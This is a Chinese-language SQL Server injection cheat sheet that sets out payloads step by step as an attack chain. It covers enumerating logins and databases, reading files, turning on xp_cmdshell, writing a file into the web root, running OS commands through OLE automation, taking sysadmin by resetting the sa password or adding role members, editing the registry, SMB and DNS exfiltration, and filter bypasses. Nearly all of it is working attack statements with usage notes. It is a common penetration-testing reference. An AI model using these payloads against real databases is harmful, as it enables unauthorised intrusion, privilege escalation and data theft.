SQL Server 注入速查
========================================

这一页解决什么问题
----------------------------------------
MSSQL 的注入链条比 MySQL 长：语法只是入场券，决定能走多远的是"当前登录是不是系统管理员"和"扩展存储过程还在不在"。所以本页按能力组织语句，不按函数名组织。已经确认后端是 SQL Server（``@@version`` 有回显）之后，按下面的顺序逐组试，前一组的结论决定后一组还要不要试。

每类的判据
----------------------------------------
- 取信息：能执行 ``SELECT`` 且结果或报错能回到眼前，任何账号都行。
- 读文件：``OPENROWSET(BULK ...)`` 可用，或账号能执行 ``xp_dirtree`` 之类过程。
- 写文件：``xp_cmdshell`` 可用，或能开 ``sp_OACreate``、能改注册表。
- 提权：``IS_SRVROLEMEMBER('sysadmin')`` 返回 1，或当前账号能改别的登录口令。
- 绕过：目标只挡了空格、注释或某个关键字，需要等价写法替换。
- 版本差异：同一句在不同版本的可用性差别很大，2005 是分水岭。

取信息
----------------------------------------
- ``SELECT @@version`` 版本号与补丁级；所有版本，判断后续语句的第一依据。
- ``SELECT SERVERPROPERTY('Edition')`` 版本类型（Express/Standard/Enterprise）；2005 及以后。
- ``SELECT SERVERPROPERTY('EngineEdition')`` 引擎类型，用来区分 Azure SQL 与本地实例；2005 及以后。
- ``SELECT user_name()`` 当前库的数据库用户；所有版本。
- ``SELECT system_user`` 当前登录名，判断权限看这一个；所有版本。
- ``SELECT user`` ``user_name()`` 的兼容别名；所有版本。
- ``SELECT loginame FROM master..sysprocesses WHERE spid = @@SPID`` 定位自己这条连接对应哪个登录；所有版本。
- ``SELECT IS_SRVROLEMEMBER('sysadmin')`` 返回 1 就是最高权限，直接决定能不能用 ``xp_cmdshell``；所有版本。
- ``SELECT IS_SRVROLEMEMBER('db_owner')`` 返回 1 说明当前库可随意改；所有版本。
- ``SELECT name FROM master..syslogins`` 全部登录名；2000 起可用，2005 起也可用 ``sys.server_principals``。
- ``SELECT name FROM master..sysdatabases`` 全部库名；所有版本。
- ``select concat_ws(table_schema,table_name,column_name) from information_schema.columns`` 一次拉出"库.表.列"结构；``concat_ws`` 需要 2012 及以后。
- ``select quotename(name) from master..sysdatabases FOR XML PATH('')`` 多行压成一行并加方括号，便于塞进单条语句；所有版本。
- ``SELECT DB_NAME()`` 当前库名；所有版本。
- ``select host_name()`` 服务器主机名，用于判断站库是否分离；所有版本。
- ``exec xp_getnetname`` NetBIOS 名，同上用途；所有版本。
- ``exec xp_msver`` 服务器与操作系统的细粒度信息；所有版本。
- ``select * from sys.configurations`` 系统配置全表，先看 ``xp_cmdshell`` 的 ``value_in_use``；2005 及以后。
- ``select text from sys.dm_exec_requests cross apply sys.dm_exec_sql_text(sql_handle)`` 读出正在执行的语句，常能直接看到业务 SQL 与表名；2005 及以后。

读文件与列目录
----------------------------------------
- ``SELECT * FROM OPENROWSET(BULK N'C:\Windows\win.ini', SINGLE_CLOB) AS x`` 读文本文件；需开启 ``Ad Hoc Distributed Queries``，2005 起默认关闭。
- ``exec xp_dirtree 'C:\inetpub\wwwroot',1,1`` 列目录结构；所有版本，普通账号常可执行，也常用于触发 SMB 外带。
- ``exec xp_getfiledetails 'C:\Windows\win.ini'`` 取单个文件的大小与时间；所有版本。
- ``exec xp_fixeddrives`` 各盘剩余空间，判断有没有地方落文件；所有版本。

写文件与执行命令
----------------------------------------
- ``EXEC xp_cmdshell 'net user'`` 执行系统命令；2005 起默认关闭，需要 ``sysadmin`` 且有权限打开。
- ``EXEC sp_configure 'show advanced options',1; RECONFIGURE; EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE`` 打开 ``xp_cmdshell``；2005 及以后，需要 ``sysadmin``。
- ``exec master..xp_cmdshell 'echo 1 > C:\inetpub\wwwroot\x.asp'`` 用重定向写文件；前提同上。
- ``sp_OACreate`` / ``sp_OAMethod`` / ``sp_OASetProperty`` / ``sp_OAGetProperty`` / ``sp_OADestroy`` / ``sp_OAStop`` / ``sp_OAGetErrorInfo`` 造 WScript.Shell 对象执行命令，是 ``xp_cmdshell`` 被删后的替代；2005 及以后，需开 ``Ole Automation Procedures``。
- ``sp_makewebtask`` 把查询结果写成 HTML 文件；2005 及以后存在但默认关闭。
- ``sp_execute_external_script`` 用 R/Python 执行外部脚本；2016 及以后，需装机器学习服务。

提权
----------------------------------------
- ``ALTER LOGIN [sa] WITH PASSWORD=N'NewPassword'`` 改口令；需要 ``ALTER ANY LOGIN`` 或 sysadmin。
- ``ALTER SERVER ROLE sysadmin ADD MEMBER [someuser]`` 直接把账号提成 sysadmin；2012 及以后。
- ``EXEC sp_addsrvrolemember 'someuser','sysadmin'`` 旧写法，2000~2008 R2 常用，2012 起仍兼容。
- ``exec xp_regread N'HKEY_LOCAL_MACHINE', N'SYSTEM\CurrentControlSet\Services\MSSEARCH'`` 读注册表；所有版本，需相应权限。
- ``xp_regwrite`` / ``xp_regdeletevalue`` / ``xp_regdeletekey`` / ``xp_regaddmultistring`` 写与删注册表，可改服务路径或开远程；所有版本。原始笔记里写成了 ``xp_regdeletvalue``、``xp_regdeletkey``，正确拼写是 ``xp_regdeletevalue``、``xp_regdeletekey``。

报错、DNS 外带与其它存储过程
----------------------------------------
- ``1=convert(int,(db_name()))`` 报错注入，把库名塞进类型转换错误；所有版本，要求报错回显。
- ``SUSER_NAME()`` / ``USER_NAME()`` / ``PERMISSIONS()`` / ``DB_NAME()`` / ``FILE_NAME()`` / ``TYPE_NAME()`` / ``COL_NAME()`` 一组把元数据当字符串输出的函数，报错注入里最好用。
- ``fn_xe_file_target_read_file`` / ``fn_get_audit_file`` / ``fn_trace_gettable`` 读服务器上的文件（扩展事件、审计、跟踪），都可用于 DNS 或 SMB 外带，也能直接读日志内容；2008 及以后。
- ``xp_enumerrorlogs`` / ``xp_enumgroups`` / ``xp_loginconfig`` / ``xp_getfiledetails`` 侦察用，判断实例配置与可用路径；所有版本。
- ``xp_dirtree`` / ``xp_fileexist`` 列目录与判断可写；所有版本。

绕过
----------------------------------------
- ``SELECT /*comment*/1`` 注释插桩；所有版本。
- ``0x01`` 到 ``0x20`` 之间任一控制字符可当空格；所有版本，用于空格被过滤的场合。
- ``SELECT char(0x41)`` 返回 ``A``，``SELECT ascii('A')`` 返回 65，``SELECT char(65)+char(66)`` 返回 ``AB``；引号被过滤时用这组造字符串，所有版本。
- ``id=1 union:select password from:user`` 冒号顶替空格，只在特定解析链（IIS + 老旧驱动）上成立，不要当作通用手法。
- ``WAITFOR DELAY '0:0:3'`` 延时 3 秒；所有版本，无回显时的判据。

版本差异
----------------------------------------
- 2005 起 ``xp_cmdshell`` 默认关闭并受外围应用配置器管控，2000 默认可用。
- 2005 起 ``OPENROWSET(BULK ...)`` 需要 ``Ad Hoc Distributed Queries``。
- 2012 起有 ``concat_ws`` 与 ``TRY_CONVERT``，更早版本只能用 ``+`` 拼。
- 2016 起有 ``sp_execute_external_script``，2017 起有 ``STRING_AGG``，可替代 ``FOR XML PATH`` 的拼接写法。
- Azure SQL 没有 ``xp_cmdshell``、没有跨库 ``master..`` 查询，本页大半语句失效。

最小自检
----------------------------------------
三条语句判断当前处境：``SELECT system_user`` 看身份，``SELECT IS_SRVROLEMEMBER('sysadmin')`` 看权限，``SELECT value_in_use FROM sys.configurations WHERE name='xp_cmdshell'`` 看命令通道是否开着。三条都拿到值，再往下挑语句；任一条报权限错，就回到"取信息"一组，不要硬试写文件。

参考链接
----------------------------------------
- `Microsoft: xp_cmdshell <https://learn.microsoft.com/en-us/sql/relational-databases/system-stored-procedures/xp-cmdshell-transact-sql>`_
- `MSSQL Pentest Cheatsheet <https://github.com/Ignitetechnologies/MSSQL-Pentest-Cheatsheet>`_
- `PayloadsAllTheThings: SQL Injection <https://github.com/swisskyrepo/PayloadsAllTheThings>`_